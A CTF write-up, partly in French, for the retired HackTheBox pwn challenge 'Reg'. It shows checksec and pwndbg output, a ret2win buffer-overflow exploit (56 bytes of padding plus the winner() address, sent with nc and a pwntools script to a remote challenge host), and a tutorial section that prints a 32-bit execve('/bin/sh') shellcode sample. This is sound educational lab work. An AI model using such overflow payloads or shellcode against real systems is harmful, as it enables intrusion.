# Reg(Pwn)

- CHECKING
    
    ```csharp
    ┌──(rogue㉿rogue)-[~/…/HTB/Retired/Pwn/Reg]
    └─$ checksec --file=reg        
    RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified       Fortifiable     FILE
    Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   No RUNPATH   80 Symbols        No    0               3               reg
    
    ```
    

- DEBUGGING
    
    ```csharp
    └─$ gdb-pwndbg ./reg                              
    Reading symbols from ./reg...
    (No debugging symbols found in ./reg)
    pwndbg: loaded 201 pwndbg commands. Type pwndbg [filter] for a list.
    pwndbg: created 13 GDB functions (can be used with print/break). Type help function to see them.
    ------- tip of the day (disable with set show-tips off) -------
    Use the spray command to spray memory with cyclic pattern or specified value
    pwndbg> info functions
    All defined functions:
    
    Non-debugging symbols:
    0x0000000000401000  _init
    0x0000000000401030  puts@plt
    0x0000000000401040  fclose@plt
    0x0000000000401050  printf@plt
    0x0000000000401060  alarm@plt
    0x0000000000401070  fgets@plt
    0x0000000000401080  gets@plt
    0x0000000000401090  setvbuf@plt
    0x00000000004010a0  fopen@plt
    0x00000000004010b0  _start
    0x00000000004010e0  _dl_relocate_static_pie
    0x00000000004010f0  deregister_tm_clones
    0x0000000000401120  register_tm_clones
    0x0000000000401160  __do_global_dtors_aux
    0x0000000000401190  frame_dummy
    0x0000000000401196  initialize
    0x0000000000401206  winner
    0x000000000040126a  run
    0x00000000004012ad  main
    0x00000000004012d0  __libc_csu_init
    0x0000000000401340  __libc_csu_fini
    0x0000000000401348  _fini
    pwndbg> disas winner 
    Dump of assembler code for function winner:
       0x0000000000401206 <+0>:     push   rbp
       0x0000000000401207 <+1>:     mov    rbp,rsp
       0x000000000040120a <+4>:     sub    rsp,0x410
       0x0000000000401211 <+11>:    lea    rdi,[rip+0xdec]        # 0x402004
       0x0000000000401218 <+18>:    call   0x401030 <puts@plt>
       0x000000000040121d <+23>:    lea    rsi,[rip+0xdf1]        # 0x402015
       0x0000000000401224 <+30>:    lea    rdi,[rip+0xdec]        # 0x402017
       0x000000000040122b <+37>:    call   0x4010a0 <fopen@plt>
       0x0000000000401230 <+42>:    mov    QWORD PTR [rbp-0x8],rax
       0x0000000000401234 <+46>:    mov    rdx,QWORD PTR [rbp-0x8]
       0x0000000000401238 <+50>:    lea    rax,[rbp-0x410]
       0x000000000040123f <+57>:    mov    esi,0x400
       0x0000000000401244 <+62>:    mov    rdi,rax
       0x0000000000401247 <+65>:    call   0x401070 <fgets@plt>
       0x000000000040124c <+70>:    lea    rax,[rbp-0x410]
       0x0000000000401253 <+77>:    mov    rdi,rax
       0x0000000000401256 <+80>:    call   0x401030 <puts@plt>
       0x000000000040125b <+85>:    mov    rax,QWORD PTR [rbp-0x8]
       0x000000000040125f <+89>:    mov    rdi,rax
       0x0000000000401262 <+92>:    call   0x401040 <fclose@plt>
       0x0000000000401267 <+97>:    nop
       0x0000000000401268 <+98>:    leave
       0x0000000000401269 <+99>:    ret
    End of assembler dump.
    pwndbg> cyclic 100
    aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa
    pwndbg> run
    Starting program: /home/rogue/Desktop/CTF/HTB/Retired/Pwn/Reg/reg                                                   
    [Thread debugging using libthread_db enabled]
    Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".
    Enter your name : aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa
    Registered!
    
    Program received signal SIGSEGV, Segmentation fault.
    0x00000000004012ac in run ()
    LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
    ───────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]───────────────────────────────
     RAX  0xc
     RBX  0x7fffffffdd48 —▸ 0x7fffffffe0e4 ◂— '/home/rogue/Desktop/CTF/HTB/Retired/Pwn/Reg/reg'
     RCX  0x7ffff7ea7936 (write+22) ◂— add rsp, 0x18
     RDX  0
     RDI  0x7ffff7f8c7b0 (_IO_stdfile_1_lock) ◂— 0
     RSI  0x7ffff7f8b643 (_IO_2_1_stdout_+131) ◂— 0xf8c7b0000000000a /* '\n' */
     R8   0
     R9   0
     R10  0
     R11  0x202
     R12  0
     R13  0x7fffffffdd58 —▸ 0x7fffffffe114 ◂— 0x5245545f5353454c ('LESS_TER')
     R14  0x7ffff7ffd000 (_rtld_global) —▸ 0x7ffff7ffe310 ◂— 0
     R15  0
     RBP  0x6161616e6161616d ('maaanaaa')
     RSP  0x7fffffffdc28 ◂— 'oaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa'
     RIP  0x4012ac (run+66) ◂— ret 
    ────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]────────────────────────────────────────
     ► 0x4012ac <run+66>    ret                                <0x616161706161616f>
        ↓
    
    ─────────────────────────────────────────────────────[ STACK ]──────────────────────────────────────────────────────
    00:0000│ rsp 0x7fffffffdc28 ◂— 'oaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa'
    01:0008│     0x7fffffffdc30 ◂— 'qaaaraaasaaataaauaaavaaawaaaxaaayaaa'
    02:0010│     0x7fffffffdc38 ◂— 'saaataaauaaavaaawaaaxaaayaaa'
    03:0018│     0x7fffffffdc40 ◂— 'uaaavaaawaaaxaaayaaa'
    04:0020│     0x7fffffffdc48 ◂— 'waaaxaaayaaa'
    05:0028│     0x7fffffffdc50 ◂— 0x61616179 /* 'yaaa' */
    06:0030│     0x7fffffffdc58 —▸ 0x7fffffffdd48 —▸ 0x7fffffffe0e4 ◂— '/home/rogue/Desktop/CTF/HTB/Retired/Pwn/Reg/reg'
    07:0038│     0x7fffffffdc60 —▸ 0x7fffffffdd48 —▸ 0x7fffffffe0e4 ◂— '/home/rogue/Desktop/CTF/HTB/Retired/Pwn/Reg/reg'
    ───────────────────────────────────────────────────[ BACKTRACE ]────────────────────────────────────────────────────
     ► 0         0x4012ac run+66
       1 0x616161706161616f None
       2 0x6161617261616171 None
       3 0x6161617461616173 None
       4 0x6161617661616175 None
       5 0x6161617861616177 None
       6       0x61616179 None
       7   0x7fffffffdd48 None
    ────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
    pwndbg> cyclic -l oaaa
    Lookup pattern must be 8 bytes (use `-n <length>` to lookup pattern of different length)
    pwndbg> cyclic -l oaaa
    Lookup pattern must be 8 bytes (use `-n <length>` to lookup pattern of different length)
    pwndbg> cyclic -l oaaa -n 4
    Finding cyclic pattern of 4 bytes: b'oaaa' (hex: 0x6f616161)
    Found at offset 56
    
    pwndbg> run
    Starting program: /home/rogue/Desktop/CTF/HTB/Retired/Pwn/Reg/reg 
    [Thread debugging using libthread_db enabled]
    Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".
    Enter your name : AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCC
    Registered!
    
    0x00000000004012ac in run ()
    LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
    ───────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]───────────────────────────────
     RAX  0xc
     RBX  0x7fffffffdd48 —▸ 0x7fffffffe0e4 ◂— '/home/rogue/Desktop/CTF/HTB/Retired/Pwn/Reg/reg'
     RCX  0x7ffff7ea7936 (write+22) ◂— add rsp, 0x18
     RDX  0
     RDI  0x7ffff7f8c7b0 (_IO_stdfile_1_lock) ◂— 0
     RSI  0x7ffff7f8b643 (_IO_2_1_stdout_+131) ◂— 0xf8c7b0000000000a /* '\n' */
     R8   0
     R9   0
     R10  0
     R11  0x202
     R12  0
     R13  0x7fffffffdd58 —▸ 0x7fffffffe114 ◂— 0x5245545f5353454c ('LESS_TER')
     R14  0x7ffff7ffd000 (_rtld_global) —▸ 0x7ffff7ffe310 ◂— 0
     R15  0
     RBP  0x4141414141414141 ('AAAAAAAA')
     RSP  0x7fffffffdc28 ◂— 'BBBBBBCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCC'
     RIP  0x4012ac (run+66) ◂— ret 
    ────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]────────────────────────────────────────
     ► 0x4012ac <run+66>    ret                                <0x4343424242424242>
        ↓
    
    ─────────────────────────────────────────────────────[ STACK ]──────────────────────────────────────────────────────
    00:0000│ rsp 0x7fffffffdc28 ◂— 'BBBBBBCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCC'
    01:0008│     0x7fffffffdc30 ◂— 'CCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCCC'
    ... ↓        5 skipped
    07:0038│     0x7fffffffdc60 —▸ 0x7fffffffdd00 ◂— 0
    ───────────────────────────────────────────────────[ BACKTRACE ]────────────────────────────────────────────────────
     ► 0         0x4012ac run+66
       1 0x4343424242424242 None
       2 0x4343434343434343 None
       3 0x4343434343434343 None
       4 0x4343434343434343 None
       5 0x4343434343434343 None
       6 0x4343434343434343 None
       7 0x4343434343434343 None
    ────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
    pwndbg> info sta
    stack                      static-tracepoint-markers  
    pwndbg> info stack 
    #0  0x00000000004012ac in run ()
    #1  0x4343424242424242 in ?? ()
    #2  0x4343434343434343 in ?? ()
    #3  0x4343434343434343 in ?? ()
    #4  0x4343434343434343 in ?? ()
    #5  0x4343434343434343 in ?? ()
    #6  0x4343434343434343 in ?? ()
    #7  0x4343434343434343 in ?? ()
    #8  0x00007fffffffdd00 in ?? ()
    #9  0x3059088fcbfaf755 in ?? ()
    #10 0x0000000000000000 in ?? ()
    pwndbg> jump win
    winner    wint_t.h  
    pwndbg> jump winner 
    Continuing at 0x40120a.
    
    Program received signal SIGALRM, Alarm clock.
    Congratulations!
    Program received signal SIGBUS, Bus error.
    0x0000000000401230 in winner ()
    LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
    ───────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]───────────────────────────────
    *RAX  0x4052a0 ◂— 0xfbad2488
     RBX  0x7fffffffdd48 —▸ 0x7fffffffe0e4 ◂— '/home/rogue/Desktop/CTF/HTB/Retired/Pwn/Reg/reg'
    *RCX  0xe506a5b18136d300
    *RDX  8
    *RDI  0x402016 ◂— 0x78742e67616c6600
    *RSI  0x2c
     R8   0
     R9   0
     R10  0
     R11  0x202
     R12  0
     R13  0x7fffffffdd58 —▸ 0x7fffffffe114 ◂— 0x5245545f5353454c ('LESS_TER')
     R14  0x7ffff7ffd000 (_rtld_global) —▸ 0x7ffff7ffe310 ◂— 0
     R15  0
     RBP  0x4141414141414141 ('AAAAAAAA')
    *RSP  0x7fffffffd818 —▸ 0x7ffff7f8a963 (_IO_2_1_stdin_+131) ◂— 0xf8c7c0000000000a /* '\n' */
    *RIP  0x401230 (winner+42) ◂— mov qword ptr [rbp - 8], rax
    ────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]────────────────────────────────────────
     ► 0x401230 <winner+42>    mov    qword ptr [rbp - 8], rax     <Cannot dereference [0x4141414141414139]>
       0x401234 <winner+46>    mov    rdx, qword ptr [rbp - 8]
       0x401238 <winner+50>    lea    rax, [rbp - 0x410]
       0x40123f <winner+57>    mov    esi, 0x400                   ESI => 0x400
       0x401244 <winner+62>    mov    rdi, rax
       0x401247 <winner+65>    call   fgets@plt                   <fgets@plt>
     
       0x40124c <winner+70>    lea    rax, [rbp - 0x410]
       0x401253 <winner+77>    mov    rdi, rax
       0x401256 <winner+80>    call   puts@plt                    <puts@plt>
     
       0x40125b <winner+85>    mov    rax, qword ptr [rbp - 8]
       0x40125f <winner+89>    mov    rdi, rax
    ─────────────────────────────────────────────────────[ STACK ]──────────────────────────────────────────────────────
    00:0000│ rsp 0x7fffffffd818 —▸ 0x7ffff7f8a963 (_IO_2_1_stdin_+131) ◂— 0xf8c7c0000000000a /* '\n' */
    01:0008│     0x7fffffffd820 —▸ 0x402033 ◂— 'Registered!'
    02:0010│     0x7fffffffd828 ◂— 0
    03:0018│     0x7fffffffd830 ◂— 0
    04:0020│     0x7fffffffd838 —▸ 0x7ffff7db5cd8 ◂— 0xf001200000ef3
    05:0028│     0x7fffffffd840 —▸ 0x7fffffffd890 —▸ 0x7ffff7db5cd8 ◂— 0xf001200000ef3
    06:0030│     0x7fffffffd848 —▸ 0x7ffff7ffe6b0 —▸ 0x7ffff7ffe608 —▸ 0x7ffff7fbf6c0 —▸ 0x7ffff7ffe310 ◂— ...
    07:0038│     0x7fffffffd850 ◂— 0
    ───────────────────────────────────────────────────[ BACKTRACE ]────────────────────────────────────────────────────
     ► 0         0x401230 winner+42
    ────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
    pwndbg> disassemble winner 
    Dump of assembler code for function winner:
       0x0000000000401206 <+0>:     push   rbp
       0x0000000000401207 <+1>:     mov    rbp,rsp
       0x000000000040120a <+4>:     sub    rsp,0x410
       0x0000000000401211 <+11>:    lea    rdi,[rip+0xdec]        # 0x402004
       0x0000000000401218 <+18>:    call   0x401030 <puts@plt>
       0x000000000040121d <+23>:    lea    rsi,[rip+0xdf1]        # 0x402015
       0x0000000000401224 <+30>:    lea    rdi,[rip+0xdec]        # 0x402017
       0x000000000040122b <+37>:    call   0x4010a0 <fopen@plt>
    => 0x0000000000401230 <+42>:    mov    QWORD PTR [rbp-0x8],rax
       0x0000000000401234 <+46>:    mov    rdx,QWORD PTR [rbp-0x8]
       0x0000000000401238 <+50>:    lea    rax,[rbp-0x410]
       0x000000000040123f <+57>:    mov    esi,0x400
       0x0000000000401244 <+62>:    mov    rdi,rax
       0x0000000000401247 <+65>:    call   0x401070 <fgets@plt>
       0x000000000040124c <+70>:    lea    rax,[rbp-0x410]
       0x0000000000401253 <+77>:    mov    rdi,rax
       0x0000000000401256 <+80>:    call   0x401030 <puts@plt>
       0x000000000040125b <+85>:    mov    rax,QWORD PTR [rbp-0x8]
       0x000000000040125f <+89>:    mov    rdi,rax
       0x0000000000401262 <+92>:    call   0x401040 <fclose@plt>
       0x0000000000401267 <+97>:    nop
       0x0000000000401268 <+98>:    leave
       0x0000000000401269 <+99>:    ret
    End of assembler dump.
    pwndbg> run < payload
    Starting program: /home/rogue/Desktop/CTF/HTB/Retired/Pwn/Reg/reg < payload
    [Thread debugging using libthread_db enabled]
    Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".
    Enter your name : Registered!
    Congratulations!
    flag(fake_for_test)
    
    0x0000000000000001 in ?? ()
    LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
    ───────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]───────────────────────────────
     RAX  0
     RBX  0x7fffffffdd48 —▸ 0x7fffffffe0e4 ◂— '/home/rogue/Desktop/CTF/HTB/Retired/Pwn/Reg/reg'
     RCX  0x405
     RDX  0x405010 ◂— 0
     RDI  0x4052a0 ◂— 0x405
     RSI  0
     R8   0x1e0
     R9   0
     R10  3
     R11  0x297
     R12  0
     R13  0x7fffffffdd58 —▸ 0x7fffffffe114 ◂— 0x5245545f5353454c ('LESS_TER')
     R14  0x7ffff7ffd000 (_rtld_global) —▸ 0x7ffff7ffe310 ◂— 0
     R15  0
     RBP  0x4141414141414141 ('AAAAAAAA')
     RSP  0x7fffffffdc38 —▸ 0x7ffff7dccca8 (__libc_start_call_main+120) ◂— mov edi, eax
     RIP  1
    ────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]────────────────────────────────────────
    Invalid address 0x1
    
    ─────────────────────────────────────────────────────[ STACK ]──────────────────────────────────────────────────────
    00:0000│ rsp 0x7fffffffdc38 —▸ 0x7ffff7dccca8 (__libc_start_call_main+120) ◂— mov edi, eax
    01:0008│     0x7fffffffdc40 —▸ 0x7fffffffdd30 —▸ 0x7fffffffdd38 ◂— 0x38 /* '8' */
    02:0010│     0x7fffffffdc48 —▸ 0x4012ad (main) ◂— push rbp
    03:0018│     0x7fffffffdc50 ◂— 0x100400040 /* '@' */
    04:0020│     0x7fffffffdc58 —▸ 0x7fffffffdd48 —▸ 0x7fffffffe0e4 ◂— '/home/rogue/Desktop/CTF/HTB/Retired/Pwn/Reg/reg'
    05:0028│     0x7fffffffdc60 —▸ 0x7fffffffdd48 —▸ 0x7fffffffe0e4 ◂— '/home/rogue/Desktop/CTF/HTB/Retired/Pwn/Reg/reg'
    06:0030│     0x7fffffffdc68 ◂— 0xc9cf4f16e50bf666
    07:0038│     0x7fffffffdc70 ◂— 0
    ───────────────────────────────────────────────────[ BACKTRACE ]────────────────────────────────────────────────────
     ► 0              0x1 None
       1   0x7ffff7dccca8 __libc_start_call_main+120
       2   0x7ffff7dccd65 __libc_start_main+133
       3         0x4010de _start+46
    ─────────────────────────────────────────────────────────────────────────────────────────────────────
    
    ```
    

- EXPLOIT
    
    ```csharp
    ┌──(rogue㉿rogue)-[~/…/HTB/Retired/Pwn/Reg]
    └─$ python3 -c 'print ("A" * 56 + "\x06\x12\x40")' 
    AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA@
    
    ┌──(rogue㉿rogue)-[~/…/HTB/Retired/Pwn/Reg]
    └─$ python3 -c 'print ("A" * 56 + "\x06\x12\x40")' > payload
                                                                                                                        
    ┌──(rogue㉿rogue)-[~/…/HTB/Retired/Pwn/Reg]
    └─$ nc 94.237.54.192 31539
    (UNKNOWN) [94.237.54.192] 31539 (?) : Connection refused
                                                                                                                        
    ┌──(rogue㉿rogue)-[~/…/HTB/Retired/Pwn/Reg]
    └─$ nc 94.237.55.43 50516
    Enter your name : rogue
    Registered!
                                                                                                                        
    ┌──(rogue㉿rogue)-[~/…/HTB/Retired/Pwn/Reg]
    └─$ nc 94.237.55.43 50516 < payload 
    Enter your name : Registered!
    Congratulations!
    HTB{REDACTED}
    
    ```
    

- COURS
    
    
    ---
    
    ## Objectif du Challenge
    
    On a un petit programme (`reg`) vulnérable à un **buffer overflow**, ce qui va nous permettre de prendre le contrôle de l'exécution et **d'appeler une fonction cachée** nommée `winner()` qui affiche le flag.
    
    ---
    
    ## 1. **Vérification des protections** : `checksec`
    
    ```bash
    checksec --file=reg
    
    ```
    
    ### Résultat typique :
    
    ```
    RELRO           STACK CANARY      NX            PIE             FILE
    Partial RELRO   No canary found   NX enabled    No PIE          reg
    
    ```
    
    ### Décryptage des protections :
    
    | Protection | Définition | Présent ? | Conséquence |
    | --- | --- | --- | --- |
    | RELRO | Protection partielle de la table GOT (évite modification de fonctions dynamiques). | Partiel | Pas important ici |
    | CANARY | Valeur secrète posée dans la pile pour détecter les overflows. | Non |  On peut overflow la pile **sans détection**. |
    | NX (No eXecute) | Empêche d’exécuter du code depuis la pile (protection contre shellcode). | Oui |  On ne peut **pas injecter de shellcode** sur la pile. |
    | PIE | L’adresse du code change à chaque exécution (exécutable à position indépendante). | Non |  Les adresses comme `0x401206` sont **fixes**. |
    
    ### À retenir
    
    On ne pourra **pas injecter un shellcode**, mais **on pourra sauter vers une fonction existante (ROP ou fonction `winner`)**, car **les adresses ne changent pas** (`No PIE`) et on n’a pas de canary.
    
    ---
    
    ## 2. **Observation du comportement du binaire**
    
    ```bash
    ./reg
    
    ```
    
    > Il demande un nom, puis affiche “Registered!”. Rien d’autre à l’écran.
    > 
    
    ---
    
    ## 3. **Reverse Engineering du code**
    
    On regarde les fonctions avec Ghidra, IDA ou GDB.
    
    ### Fonction `main()`
    
    ```c
    int main() {
        run();
        return 0;
    }
    
    ```
    
    → Le vrai travail est dans `run()`.
    
    ---
    
    ### Fonction `run()`
    
    ```c
    void run(void) {
        char local_38[48];
        initialize();
        printf("Enter your name : ");
        gets(local_38);
        puts("Registered!");
    }
    
    ```
    
    ### Vulnérabilité ici :
    
    ```c
    gets(local_38);
    
    ```
    
    - `gets()` lit l'entrée **sans limite de taille**.
    - Le buffer fait **48 octets** → si tu envoies plus, tu **dépasses le buffer**, et tu **écrases l’adresse de retour (RIP)**.
    - C’est ce qu’on appelle un **buffer overflow**.
    
    ---
    
    ### Fonction `winner()`
    
    ```c
    void winner(void) {
        char local_418[1032];
        FILE *local_10;
        puts("Congratulations!");
        local_10 = fopen("flag.txt","r");
        fgets(local_418, 0x400, local_10);
        puts(local_418);
        fclose(local_10);
    }
    
    ```
    
    → Si on arrive à **exécuter cette fonction**, on obtient le flag.
    
    ---
    
    ## 4. Exploitation : prendre le contrôle du `RIP`
    
    ### Objectif
    
    Écraser l’adresse de retour (RIP) pour la rediriger vers `winner()`.
    
    ---
    
    ### Étape 1 : Trouver l’**offset**
    
    On génère un pattern unique avec `cyclic` :
    
    ```bash
    cyclic 100
    
    ```
    
    On copie ce motif dans l'entrée :
    
    ```bash
    python3 -c 'print(cyclic(100))' | ./reg
    
    ```
    
    Puis on récupère l’adresse du crash (dans RIP) avec `gdb`, `pwndbg` ou le message de `segfault`.
    
    > Exemple : RIP = 0x41326441
    > 
    
    On utilise `cyclic -l` :
    
    ```bash
    cyclic -l 0x41326441
    
    ```
    
    → **Offset = 56** (ou 96 selon ton cas).
    
    ---
    
    ### Étape 2 : Adresse de la fonction `winner()`
    
    On la récupère avec `nm` :
    
    ```bash
    nm reg | grep winner
    
    ```
    
    > Ex : 0000000000401206 T winner
    > 
    
    → C’est l’adresse qu’on veut mettre dans RIP.
    
    ---
    
    ### Étape 3 : Construire le payload
    
    Le système est 64-bit **little-endian**, donc il faut écrire l’adresse **à l’envers** :
    
    ```python
    b'\x06\x12\x40\x00\x00\x00\x00\x00'
    
    ```
    
    ### Payload final :
    
    ```python
    payload = b'A' * 56 + b'\x06\x12\x40\x00\x00\x00\x00\x00'
    
    ```
    
    ---
    
    ## 5. Exploit en local avec `pwntools`
    
    ```python
    from pwn import *
    
    # context pour architecture et logs
    context.binary = './reg'
    context.log_level = 'debug'
    
    # payload
    payload = b'A' * 56 + p64(0x401206)
    
    # process local ou distant
    # p = process('./reg')
    p = remote("94.237.54.192", 31539)
    
    # interaction
    p.sendlineafter("Enter your name :", payload)
    p.interactive()
    
    ```
    
    ---
    
    ## Récapitulatif pour noob
    
    | Élément | Explication |
    | --- | --- |
    | `gets()` | Fonction dangereuse qui lit sans limite, cause des overflows. |
    | Buffer overflow | Technique pour écraser la mémoire (ici l’adresse de retour d’une fonction). |
    | RIP (Return Pointer) | Contient l’adresse de l’instruction suivante. Si on le contrôle, on redirige l’exécution. |
    | `cyclic` | Crée un motif unique pour savoir où commence le crash. |
    | `p64(addr)` | Convertit une adresse en format 64 bits little-endian. |
    | `pwntools` | Outil Python pour interagir facilement avec les binaires, envoyer payloads, etc. |
    
    ---
    
    ---
    
    ## 1. Le **Pattern** dans un buffer overflow
    
    ### Définition
    
    Un **pattern** est une **chaîne de caractères unique** générée de manière à ce qu’aucune combinaison ne se répète.
    
    ### Pourquoi ?
    
    Quand on cause un **crash** (overflow), on veut savoir **exactement combien d’octets** on a besoin pour **atteindre le RIP** (l'adresse de retour).
    
    → C’est là qu’on utilise un **pattern** au lieu d’envoyer juste "A" * 100.
    
    ---
    
    ### Exemple
    
    Avec **pwntools** :
    
    ```bash
    cyclic 100
    
    ```
    
    Résultat (tronqué) :
    
    ```
    aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaa...
    
    ```
    
    Ensuite, tu l'injectes :
    
    ```bash
    python3 -c 'from pwn import *; print(cyclic(100))' | ./reg
    
    ```
    
    Et si le programme crash, tu regardes la valeur qui a écrasé `RIP` (ex: `0x6161616a`), tu fais :
    
    ```bash
    cyclic -l 0x6161616a
    
    ```
    
    Et ça te dit : `Exact match at offset 56`.
    
     → **Tu sais que tu dois envoyer 56 octets pour arriver à RIP**.
    
    ---
    
    ## 2. Le **Shellcode**
    
    ### Définition
    
    Un **shellcode** est un **petit morceau de code** machine que tu injectes dans un programme vulnérable pour **prendre le contrôle**.
    
    Exemples typiques :
    
    - ouvrir un shell (`/bin/sh`)
    - lire un fichier
    - créer une connexion reverse shell
    
    ### Mais ici, pourquoi on ne l’utilise **pas** ?
    
    > Dans checksec, on a vu :
    > 
    
    ```
    NX enabled
    
    ```
    
     Cela signifie que la pile (stack) **n’est pas exécutable**.
    
    Même si tu mets un shellcode dans le buffer, **il ne sera pas exécuté**.
    
    Donc ici, on fait un **ret2func** (on saute vers une fonction existante comme `winner()`), **pas du shellcode**.
    
    ---
    
    ### Exemple de shellcode (pour `/bin/sh`, architecture 32 bits) :
    
    ```nasm
    "\x31\xc0\x50\x68\x2f\x2f\x73\x68"  # push //sh
    "\x68\x2f\x62\x69\x6e\x89\xe3\x50"  # push /bin
    "\x53\x89\xe1\xb0\x0b\xcd\x80"      # execve("/bin/sh")
    
    ```
    
    → On l’envoie dans le buffer et on saute à son adresse… sauf que ici, ça ne marche pas à cause du **NX bit**.
    
    ---
    
    ## 3. Le **Little Endian**
    
    ### Définition
    
    C’est une manière de stocker les **valeurs multi-octets** en mémoire.
    
    En **little endian**, on stocke **l’octet le moins significatif en premier**.
    
    ### Ex :
    
    Adresse hexadécimale :
    
    ```
    0x401206
    
    ```
    
    ### En little endian (64 bits) :
    
    ```
    \x06\x12\x40\x00\x00\x00\x00\x00
    
    ```
    
    (les 6 premiers octets inversés + padding nul pour faire 8 octets)
    
    Pourquoi ça compte en **pwn** ?
    
    Car quand tu écris une adresse dans un payload, tu dois **respecter l’ordre mémoire de ton architecture**.
    
    ---
    
    ### Exemple dans `pwntools` :
    
    ```python
    from pwn import *
    p64(0x401206)
    
    ```
    
    → Retourne : `b'\x06\x12\x40\x00\x00\x00\x00\x00'`
    
    ---